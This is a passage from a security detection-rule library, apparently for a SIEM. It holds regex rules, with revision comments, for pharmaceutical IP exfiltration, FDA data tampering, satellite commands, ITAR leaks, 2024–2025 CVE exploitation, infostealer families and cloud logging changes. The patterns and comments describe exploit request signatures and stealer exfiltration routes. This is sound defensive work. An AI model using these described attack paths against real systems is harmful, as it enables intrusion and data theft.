      { field: "message", operator: "regex", value: "(?i)(drug.*formula.*download|proprietary.*formula.*export|pharmaceutical.*IP.*exfil|synthesis.*route.*download|entity_type[\\s:=\\\"]{1,4}(?:molecule|compound|sequence)[^\\n]{0,120}count[\\s:=\\\"]{1,4}\\d{3,}|returned[\\s_]?\\d{4,}[^\\n]{0,30}rows?[^\\n]{0,60}(?:COMPOUND|FORMULATION|MOLECULE)|format[\\s:=\\\"]{1,4}(?:sdf|mol2?)\\b[^\\n]{0,80}(?:export|download))" },
    ],
    ruleLogic: { threshold: 2 },
    timeWindowMinutes: 15,
    outputSeverity: "critical",
    outputCategory: "Data Exfiltration",
    alertTitle: "Pharmaceutical IP Theft Attempt",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1213"],
  },
  {
    name: "FDA Regulatory Submission Data Tampering",
    description: "Detects unauthorized modification of FDA regulatory submission documents or validation data.",
    ruleType: "pattern_match",
    conditions: [
      // Was `FDA.*submission.*tamper`. A GxP system reports this as an audit
      // trail being switched off, a locked eCTD document changed afterwards, a
      // record deleted without a reason code, or an electronic signature bypassed
      // — all of which are 21 CFR Part 11 events. An audit trail being ENABLED is
      // the control working.
      { field: "message", operator: "regex", value: "(?i)(21[\\s_-]?CFR[\\s_-]?Part[\\s_-]?11|audit[\\s_-]?trail[^\\n]{0,40}(disabl|delet|purg|turned?[\\s_-]?off)|(GxP|GMP|GLP)[^\\n]{0,60}(modif|delet|alter)[^\\n]{0,40}(unauthori[sz]|without)|(eCTD|submission)[^\\n]{0,50}(document|dataset|record)[^\\n]{0,40}(modif|alter|tamper|delet)|(electronic[\\s_-]?signature|e-?signature)[^\\n]{0,30}(bypass|forged|reused))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Data Manipulation",
    alertTitle: "FDA Regulatory Data Tampering Detected",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },

  // ── Agriculture & Food Safety ─────────────────────────────────────────────────
  {
    name: "Agricultural IoT Sensor Tampering",
    description: "Detects tampering with precision agriculture IoT sensors controlling irrigation, fertilization, or crop monitoring.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch needed the log to state a CONCLUSION, so the rule could not
      // fire on a real estate however the attack went. The verdict branches stay
      // — a product that genuinely says this is real evidence — and what the
      // system actually records is added alongside.
      { field: "message", operator: "regex", value: "(?i)((tamper[\\s_-]?(switch|alarm|detect|flag)|enclosure[\\s_-]?(open|breach)|case[\\s_-]?intrusion|calibration[^\\n]{0,20}(chang|overrid|reset))[^\\n]{0,60}(sensor|node|gateway|probe|irriga|soil|silo|livestock|greenhouse)|(soil|moisture|silo|irrigation|livestock|greenhouse|grain)[^\\n]{0,30}sensor[^\\n]{0,40}(tamper|spoof|unauthori[sz]|implausible|out[\\s_-]?of[\\s_-]?range))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 15,
    outputSeverity: "high",
    outputCategory: "ICS/OT",
    alertTitle: "Agricultural IoT Sensor Tampering",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },

  // ── Space & Defense Contractors ───────────────────────────────────────────────
  {
    name: "Satellite Ground Station Unauthorized Command",
    description: "Detects unauthorized command sequences sent to satellite ground stations or mission control systems.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "Satellite Ground Station Unauthorized Access", a prose chain
      // for the same technique. Three of its branches were already covered
      // here; the rest are folded in. SATCOM is the term the defence and
      // maritime side uses where this pack said spacecraft, telemetry tampering
      // is the downlink counterpart of an unauthorised uplink -- a ground
      // station that trusts forged telemetry commands the wrong thing next --
      // and a ground station under attack is worth the same alert as one taking
      // rogue commands. CCSDS, APID and telecommand frames stay the backbone of
      // the rule because they are the wire vocabulary rather than a description
      // of it.
      { field: "message", operator: "regex", value: "(?i)((telecommand|\\bTC\\b[\\s_-]?(frame|packet)|\\bCCSDS\\b|\\bAPID\\b|uplink|\\bSATCOM\\b)[^\\n]{0,50}(unauthori[sz]|unexpected|reject|invalid|spoof|replay|denied|tamper)|ground[\\s_-]?station[^\\n]{0,40}(unauthori[sz]|unexpected[\\s_-]?command|rogue|compromis|attack)|(spacecraft|satellite)[^\\n]{0,30}(command|telemetry)[^\\n]{0,30}(unauthori[sz]|reject|invalid|spoof|tamper|out[\\s_-]?of[\\s_-]?sequence))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "ICS/OT",
    alertTitle: "Satellite Ground Station Unauthorized Command",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },
  {
    name: "Defense Contractor ITAR Data Exfiltration",
    description: "Detects potential exfiltration of ITAR-controlled technical data from defense contractor systems.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "CMMC Cybersecurity Maturity Model Violation", a critical prose
      // chain over the same markings this rule already reads. CUI, ITAR, NOFORN
      // and export-controlled were all here; CMMC and DFARS were not, and they
      // are the two words a defence subcontractor's own tooling uses -- CMMC is
      // the maturity model the assessment is against, DFARS 252.204-7012 is the
      // clause in the contract that requires it. The markings are the detection
      // because a marking is a fact stamped on the file: nothing else has to be
      // true for CUI leaving on a USB stick to be the finding.
      { field: "message", operator: "regex", value: "(?i)((\\bITAR\\b|\\bEAR99\\b|export[\\s_-]?controlled|\\bCUI\\b|controlled[\\s_-]?unclassified|\\bNOFORN\\b|\\bCMMC\\b|\\bDFARS\\b|technical[\\s_-]?data[\\s_-]?package)[^\\n]{0,80}(upload|exfil|transfer|email|copied|\\bUSB\\b|external|shared|unauthori[sz]|violat)|(upload|exfil|transfer|email|unauthori[sz]ed)[^\\n]{0,60}(\\bITAR\\b|\\bCUI\\b|export[\\s_-]?controlled|\\bNOFORN\\b|controlled[\\s_-]?unclassified))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Data Exfiltration",
    alertTitle: "ITAR-Controlled Defense Data Exfiltration",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1041"],
  },
  {
    name: "Defense Industrial Base Spearphishing Campaign",
    description: "Detects spearphishing indicators targeting defense industrial base (DIB) organizations.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(DIB.*spearphishing|defense.*contractor.*phishing|DoD.*contractor.*email.*phish|defense.*sector.*targeted.*email|pentagon.*contractor.*spearphish|mil.*contractor.*phishing.*campaign)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Initial Access",
    alertTitle: "Defense Industrial Base Spearphishing Detected",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1566.001"],
  },

  // ── 2024-2025 CVE-Specific Detection Rules ────────────────────────────────────
  {
    name: "CVE-2024-3400 PAN-OS Command Injection Exploitation",
    description: "Detects exploitation of CVE-2024-3400, a critical command injection vulnerability in Palo Alto Networks PAN-OS GlobalProtect.",
    ruleType: "pattern_match",
    conditions: [
      // Same defect as the other CVE rules: it wanted the number. The injection
      // actually rides in the SESSID cookie, lands under /var/appweb/sslvpndocs,
      // and is reached through /ssl-vpn/hipreport.esp — all of which the firewall
      // logs verbatim.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-3400|/ssl-vpn/hipreport\\.esp|/var/appweb/sslvpndocs|SESSID=[^\\n]{0,120}(\\.\\./|`|\\$\\(|%60)|GlobalProtect[^\\n]{0,60}(command[^\\n]{0,10}injection|unauthenticated[^\\n]{0,10}rce)|pan-os[^\\n]{0,40}(\\brce|command injection|arbitrary file))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-3400 PAN-OS GlobalProtect Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "CVE-2024-21762 Fortinet SSL VPN Out-of-Bounds Write",
    description: "Detects exploitation of CVE-2024-21762, a critical out-of-bounds write vulnerability in Fortinet FortiOS.",
    ruleType: "pattern_match",
    conditions: [
      // An appliance does not name its own CVE. A FortiGate writes a logid and a
      // msg; an Ivanti writes an op and an arg; sshd writes "Timeout before
      // authentication". This rule asked for the CVE number in the log line, so
      // it could only ever fire on a threat-intel feed quoting itself — never on
      // the appliance being exploited. What the exploit DOES leave is a request
      // signature, and that is matchable.
      // FortiOS leaves the request path (/remote/hostcheck_validate,
      // /remote/logincheck) and, when the overflow lands, an sslvpnd crash. An
      // ordinary failed VPN login carries neither.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-21762|CVE-2022-4247[45]|CVE-2023-2701[3]|/remote/(hostcheck_validate|\\blogincheck|fgt_lang)|fortios?[^\\n]{0,60}(out.of.bounds|buffer overflow|chunked encoding)|sslvpnd?[^\\n]{0,40}(\\bcrash|\\boverflow|\\bsegfault)|forti[^\\n]{0,40}(unauthenticated[^\\n]{0,20}rce|pre.auth[^\\n]{0,20}rce))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-21762 Fortinet FortiOS Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "CVE-2024-27198 JetBrains TeamCity Authentication Bypass",
    description: "Detects exploitation of CVE-2024-27198, a critical authentication bypass in JetBrains TeamCity.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The bypass is a path trick, and the path is what
      // the web tier logs: any URI plus ?jsp=/app/rest/... , or a REST path with a
      // ";.jsp" suffix that makes TeamCity's router treat an authenticated endpoint
      // as a static resource. Creating an admin token is the follow-on.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-27198|\\?jsp=\\/app\\/rest\\/|\\/app\\/rest\\/(users|debug\\/processes|server)[^\\n]{0,60};\\.jsp|\\/[^\\n\\s?]{0,40}\\?jsp=[^\\n\\s]{0,60}\\/app\\/rest|teamcity[^\\n]{0,70}(authentication|auth)[^\\n]{0,20}bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-27198 TeamCity Auth Bypass Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "CVE-2024-1709 ConnectWise ScreenConnect Authentication Bypass",
    description: "Detects exploitation of CVE-2024-1709, a path traversal and authentication bypass in ConnectWise ScreenConnect.",
    ruleType: "pattern_match",
    conditions: [
      // An appliance does not name its own CVE. A FortiGate writes a logid and a
      // msg; an Ivanti writes an op and an arg; sshd writes "Timeout before
      // authentication". This rule asked for the CVE number in the log line, so
      // it could only ever fire on a threat-intel feed quoting itself — never on
      // the appliance being exploited. What the exploit DOES leave is a request
      // signature, and that is matchable.
      //
      // ScreenConnect's bypass is a trailing path segment on SetupWizard.aspx —
      // the wizard itself on a fresh install has none, so the two are
      // distinguishable, and the follow-up CreateUser call is the confirmation.
      // Survivor of a pair. Rewriting "ConnectWise ScreenConnect Exploit
      // (CVE-2024-1708/1709)" on real evidence is what made the duplication
      // visible — the same mechanism as every other pair this session. Folded in
      // what the retired rule had: CVE-2024-1708 and the path-traversal wording.
      // The auth bypass is /SetupWizard.aspx WITH a trailing path segment; the
      // plain installer page has none and stays quiet.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-170[89]|SetupWizard\\.aspx\\/[^\\s\"]|\\/Services\\/PageService\\.ashx[^\\n]{0,80}(\\bCreateUser|\\bAddUser)|screenconnect[^\\n]{0,60}(auth[^\\n]{0,10}bypass|unauthenticated[^\\n]{0,20}admin|path[\\s_-]?travers|setup[\\s_-]?wizard)|connectwise[^\\n]{0,60}(auth[^\\n]{0,10}bypass|\\bRCE\\b))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-1709 ScreenConnect Auth Bypass Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "CVE-2024-6387 OpenSSH RegreSSHion RCE",
    description: "Detects exploitation of CVE-2024-6387 (RegreSSHion), a race condition in OpenSSH sshd enabling unauthenticated RCE.",
    ruleType: "pattern_match",
    conditions: [
      // An appliance does not name its own CVE. A FortiGate writes a logid and a
      // msg; an Ivanti writes an op and an arg; sshd writes "Timeout before
      // authentication". This rule asked for the CVE number in the log line, so
      // it could only ever fire on a threat-intel feed quoting itself — never on
      // the appliance being exploited. What the exploit DOES leave is a request
      // signature, and that is matchable.
      // regreSSHion is a race in sshd's SIGALRM handler, and the tell is VOLUME:
      // hundreds of pre-auth grace-time expiries from one source. One "Timeout
      // before authentication" is a laptop that closed its lid, so the count has
      // to be part of the match.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-6387|regresshion|Timeout before authentication[^\\n]{0,200}(\\b[1-9]\\d{1,}\\b[^\\n]{0,40}(\\btimeout|\\battempt)|\\bSIGALRM|LoginGraceTime)|sshd[^\\n]{0,40}(signal handler|\\bSIGALRM)[^\\n]{0,40}(\\brace|\\bexploit|\\bunsafe)|openssh[^\\n]{0,40}race[^\\n]{0,20}condition[^\\n]{0,20}rce)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-6387 RegreSSHion OpenSSH RCE Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "CVE-2024-38112 Windows MSHTML Spoofing Exploitation",
    description: "Detects exploitation of CVE-2024-38112, a Windows MSHTML platform spoofing vulnerability used in targeted attacks.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The attack is a .url shortcut whose target begins
      // mhtml: -- that prefix is what forces the retired MSHTML engine to render the
      // page, and it is written into the file and into the process command line.
      // The !x-usc: separator is the second half of the same trick.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-38112|mhtml:(https?|file):|URL=\\s{0,3}mhtml:|\\.url\\b[^\\n]{0,140}mhtml:|!x-usc:|(iexplore\\.exe|mshtml\\.dll)[^\\n]{0,70}mhtml:)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2024-38112 Windows MSHTML Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1203"],
  },
  {
    name: "CVE-2024-49113 Windows LDAP Denial of Service",
    description: "Detects exploitation of CVE-2024-49113 (LDAPNightmare), causing Windows domain controllers to crash via malicious LDAP responses.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The victim of LDAPNightmare does not report a CVE --
      // it reports that LSASS died. Windows writes an Application-log 1000 naming
      // lsass.exe and the faulting module, and on a domain controller that is a
      // reboot, so the crash beside wldap32 is the whole detection.
      { field: "message", operator: "regex", value: "(?i)(CVE-2024-4911[23]|LDAPNightmare|lsass\\.exe[^\\n]{0,90}(crash|terminated unexpectedly|Faulting|0xc0000005)[^\\n]{0,80}(wldap32|ntdsai|\\bLDAP\\b)|(CLDAP|LDAP)[^\\n]{0,60}referral[^\\n]{0,60}(malformed|oversized|crash)|(^|\\D)100[01]\\D[^\\n]{0,130}lsass\\.exe[^\\n]{0,80}wldap32\\.dll)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "CVE-2024-49113 LDAPNightmare DC DoS Exploitation",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1499"],
  },
  {
    name: "CVE-2025-0282 Ivanti Connect Secure Stack Overflow",
    description: "Detects exploitation of CVE-2025-0282, a critical stack-based buffer overflow in Ivanti Connect Secure enabling unauthenticated RCE.",
    ruleType: "pattern_match",
    conditions: [
      // An appliance does not name its own CVE. A FortiGate writes a logid and a
      // msg; an Ivanti writes an op and an arg; sshd writes "Timeout before
      // authentication". This rule asked for the CVE number in the log line, so
      // it could only ever fire on a threat-intel feed quoting itself — never on
      // the appliance being exploited. What the exploit DOES leave is a request
      // signature, and that is matchable.
      // Ivanti's is an overflow in the IF-T/TLS clientCapabilities field, reached
      // through /dana-na/auth/url_default/welcome.cgi. An ordinary VPN login
      // touches neither.
      { field: "message", operator: "regex", value: "(?i)(CVE-2025-0282|CVE-2023-4696[6]|/dana-na/auth/url_default/welcome\\.cgi|IF-T/TLS[^\\n]{0,80}(clientCapabilities|\\boverflow)|clientCapabilities[^\\n]{0,60}(\\boverflow|\\bbuffer)|/dana-na/[^\\n]{0,60}(\\btraversal|\\.\\./)|ivanti[^\\n]{0,40}(connect[^\\n]{0,10}secure|\\bpulse)[^\\n]{0,40}(\\boverflow|\\brce|unauthenticated))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "CVE-2025-0282 Ivanti Connect Secure RCE Exploitation",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },

  // ── Malware Family-Specific Detection ────────────────────────────────────────
  {
    name: "Formbook/xLoader Infostealer Activity",
    description: "Detects indicators of Formbook or xLoader infostealer malware conducting credential theft.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(formbook.*stealer|xloader.*malware|formbook.*C2|formbook.*keylog|xloader.*credential.*steal|formbook.*clipboard.*hook|xloader.*browser.*credential|formbook.*screenshot|threat=\\\"[^\\\"\\n]{0,40}(?:FormBook|XLoader))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "Formbook/xLoader Infostealer Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1056.001"],
  },
  {
    name: "Infostealer Credential Archive Exfiltration",
    description: "Detects RedLine Stealer infostealer activity, commonly used to exfiltrate browser credentials, crypto wallets, and VPN credentials.",
    ruleType: "pattern_match",
    conditions: [
      // Renamed and narrowed to the half that is a BEHAVIOUR rather than a
      // name. Its bare-name branches went to Named Malware Family Reported by
      // Endpoint Security along with nine other family rules; what stays is the
      // thing no family rule can express and no other rule in the library
      // holds: browser credentials, cookies or a wallet being collected into an
      // archive and posted to a file-drop or a chat service. That sequence is
      // what every infostealer does regardless of what it is called, and the
      // destinations are the tell -- Telegram, Discord, gofile and anonfiles
      // are where stealer logs go because they need no account and no
      // infrastructure. The family names stay in the qualified branch because
      // "RedLine stealer" and "Lumma stealer" are how a product labels this
      // exact event, but the name is no longer sufficient on its own.
      { field: "message", operator: "regex", value: "(?i)((stealer|infostealer)[^\\n]{0,40}(RedLine|Raccoon|Vidar|Lumma|Rhadamanthys|StealC|Meta|Atomic)|(browser[\\s_-]?(credential|cookie|password)|crypto[\\s_-]?wallet|\\bwallet\\b)[^\\n]{0,60}(archiv|\\.zip|\\.rar|\\.7z)[^\\n]{0,50}(upload|POST|exfil|sent)|(browser[\\s_-]?(credential|cookie|password)|wallet)[^\\n]{0,70}(telegram|discord|gofile|anonfiles|transfer\\.sh)[^\\n]{0,30}(upload|POST|exfil|bot)|stealer[\\s_-]?log[^\\n]{0,40}(upload|exfil|POST|panel))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Malware",
    alertTitle: "RedLine Stealer Credential Theft Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1555.003"],
  },
  {
    name: "Raccoon Stealer v2 Activity",
    description: "Detects Raccoon Stealer v2 (RecordBreaker) behavioral indicators including credential harvesting and C2 communication.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(raccoon.*stealer.*v2|recordbreaker.*malware|raccoon.*stealer.*C2|raccoon.*credential.*harvest|raccoon.*crypto.*wallet.*steal|raccoon.*browser.*steal|raccoon.*v2.*telegram|threat=\\\"[^\\\"\\n]{0,40}(?:Raccoon|RecordBreaker))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "Raccoon Stealer v2 Activity Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1555.003"],
  },
  {
    name: "Lumma Stealer Malware Activity",
    description: "Detects Lumma Stealer (LummaC2) activity, a rapidly growing MaaS infostealer targeting browser credentials and crypto assets.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(lumma.*stealer|lummac2.*malware|lumma.*C2|lumma.*credential.*exfil|lumma.*browser.*steal|lumma.*crypto.*wallet|lummastealer.*MaaS)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "Lumma Stealer Activity Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1555.003"],
  },
  {
    name: "Agent Tesla Keylogger/Stealer",
    description: "Detects Agent Tesla RAT/stealer activity known for email credential theft, keylogging, and clipboard monitoring.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(agent.*tesla.*keylog|agent.*tesla.*SMTP.*exfil|agent.*tesla.*FTP.*exfil|agenttesla.*credential.*steal|agent.*tesla.*browser.*cred|tesla.*RAT.*malware.*detect|threat=\\\"[^\\\"\\n]{0,40}AgentTesla)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "Agent Tesla RAT Activity Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1056.001"],
  },
  {
    name: "Vidar Stealer Activity",
    description: "Detects Vidar stealer malware indicators including C2 communication via Telegram and credential harvesting.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(vidar.*stealer|vidar.*telegram.*C2|vidar.*credential.*steal|vidar.*malware.*detect|vidar.*browser.*theft|vidar.*crypto.*steal)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "Vidar Stealer Activity Detected",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1555.003"],
  },
  {
    name: "GootLoader JavaScript Malware",
    description: "Detects GootLoader malware delivered via SEO poisoning, executing large obfuscated JavaScript files.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(gootloader.*detect|gootkit.*malware|gootloader.*js.*exec|gootloader.*SEO.*poison|gootloader.*wscript.*js|gootloader.*large.*js.*download|gootloader.*scheduled.*task)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Malware",
    alertTitle: "GootLoader JavaScript Malware Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059.007"],
  },

  // ── Cloud Misconfiguration Detections (CIS Benchmark Violations) ──────────────
  {
    name: "AWS Root Account Usage Detected",
    description: "Detects use of the AWS root account, which violates CIS AWS Benchmark 1.1 and should never be used for routine operations.",
    ruleType: "pattern_match",
    conditions: [
      // Root doing ANYTHING is worth knowing, but when the thing it did was
      // create an access key the rule above says so with the right name on it.
      // Stepping aside there turns four alerts on one event into one.
      //
      // A BARE `arn:aws:iam::\d{12}:root` IS NOT AN ACTOR. It is also how you
      // name a whole ACCOUNT as a trust-policy principal, which is the ordinary
      // way cross-account access is granted — so
      // `UpdateAssumeRolePolicy by devops` and `CreateRole by terraform`, with
      // the root ARN sitting in the policy DOCUMENT, both raised
      // "AWS Root Account Used - CIS 1.1 Violation" at critical. Every Terraform
      // run that touches a cross-account role did this. Confirmed by replay:
      // the parsed message does not even contain the word root, so the match
      // came through the raw line, which a positive `message` test is widened
      // to.
      //
      // Scoped to the actor position instead, in both renderings: the parser
      // puts the caller after `by `, and raw CloudTrail states the type outright.
      // Nothing is lost — a genuine root event satisfies one or the other.
      { field: "message", operator: "regex", value: "(?i)(\"userIdentity\"[^\\n]{0,80}\"type\"\\s*:\\s*\"Root\"|\\bby\\s+arn:aws:iam::\\d{12}:root\\b|ConsoleLogin[^\\n]{0,120}\\broot\\b|\\broot\\b[^\\n]{0,40}(\\bconsole|\\bAPI)[^\\n]{0,20}(\\blogin|\\bcall)|userType[^\\n]{0,6}Root)" },
      { field: "message", operator: "not_contains", value: "CreateAccessKey" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Privilege Escalation",
    alertTitle: "AWS Root Account Used - CIS 1.1 Violation",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1078.004"],
  },
  {
    name: "AWS MFA Not Enabled for IAM User",
    description: "Detects IAM users authenticating without MFA, violating CIS AWS Benchmark 1.2.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(iam[^\\n]{0,100}user[^\\n]{0,100}no[^\\n]{0,100}MFA[^\\n]{0,100}login|aws[^\\n]{0,100}console[^\\n]{0,100}access[^\\n]{0,100}without[^\\n]{0,100}MFA|mfaAuthenticated[^\\n]{0,100}false[^\\n]{0,100}ConsoleLogin|IAM[^\\n]{0,100}user[^\\n]{0,100}MFA[^\\n]{0,100}disabled[^\\n]{0,100}login|aws[^\\n]{0,100}signin[^\\n]{0,100}mfaAuthenticated[^\\n]{0,100}false)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "AWS IAM Login Without MFA - CIS 1.2 Violation",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1078.004"],
  },
  {
    name: "GCP Service Account Key Created by Non-Admin",
    description: "Detects creation of GCP service account keys by non-administrator accounts, which can enable persistent access.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(gcp[^\\n]{0,100}serviceAccountKey[^\\n]{0,100}create[^\\n]{0,100}non-admin|google[^\\n]{0,100}cloud[^\\n]{0,100}SA[^\\n]{0,100}key[^\\n]{0,100}created[^\\n]{0,100}user|iam.admin.serviceAccountKeys.create[^\\n]{0,100}non-admin|gcp[^\\n]{0,100}service[^\\n]{0,100}account[^\\n]{0,100}key[^\\n]{0,100}generated[^\\n]{0,100}unauthori[sz]ed|GCP[^\\n]{0,100}SA[^\\n]{0,100}JSON[^\\n]{0,100}key[^\\n]{0,100}download|google\\.iam\\.admin\\.v1\\.CreateServiceAccountKey\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "GCP Service Account Key Created by Non-Admin",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1098.001"],
  },
  {
    name: "Kubernetes Privileged Container Running in Production",
    description: "Detects privileged containers running in production Kubernetes namespaces, violating CIS Kubernetes Benchmark 5.2.1.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(privileged.*container.*production.*namespace|k8s.*privileged.*true.*prod|pod.*security.*privileged.*production|kubernetes.*privileged.*pod.*non-system|container.*securityContext.*privileged.*true.*prod|\\bcreate pods/[^\\n]{0,120}\\bns=(?:prod|production|live)[\\w-]{0,40} [^\\n]{0,200}\\bprivileged=true)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Misconfiguration",
    alertTitle: "Privileged Container in Production Kubernetes",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1611"],
  },
  {
    name: "Cloud Logging Disabled or Deleted",
    description: "Detects disabling or deletion of cloud audit logging, which violates CIS benchmarks and impairs security monitoring.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs `AWS CloudTrail Disabled` -- same technique T1562.008, same
      // critical severity, same threshold, and both fired on one StopLogging.
      // The AWS-specific forms it carried are here now: UpdateTrail with
      // IsLogging false, and PutEventSelectors setting ReadWriteType to None,
      // which is how a trail is neutered without being deleted. AND A CRITICAL
      // FALSE POSITIVE IS FIXED. The last branch paired a 40-character gap with
      // the token `cloudtrail` -- but cloudtrail is the log's SOURCE, not the
      // object of the action, and it sits next to the operation name in every
      // CloudTrail record. So DeleteBucket on a scratch bucket and DeleteUser
      // for an offboarded intern both raised CRITICAL 'Cloud Logging Disabled'.
      // The gap is now a few words rather than 40 characters, so the trail has
      // to be what is being disabled rather than merely what is reporting it.
      // Trimmed to fit the 500-character shape cap by dropping two redundant
      // spellings: PutEventSelectors is already in the API-name list, and the
      // full google.logging.v2.ConfigServiceV2 method name is covered by the
      // shorter logging.sinks/buckets form beside it.
      //
      // MICROSOFT 365 MAILBOX AUDITING BELONGS HERE TOO, and had no home
      // anywhere. `Set-OrganizationConfig -AuditDisabled $true` switches auditing
      // off for an entire tenant and `Set-MailboxAuditBypassAssociation` exempts
      // one mailbox from it — the same technique (T1562.008) as deleting a
      // CloudTrail, in a cloud this rule already covers three others of. Both
      // replayed through the live pipeline: MISS, with `Windows Audit Policy
      // Disabled` and `Database Audit Log Disabled` both being about something
      // else. Two more redundant spellings were folded to pay for the room —
      // `(Stop|Delete)ConfigurationRecorder` and `DeleteLog(Group|Stream)`.
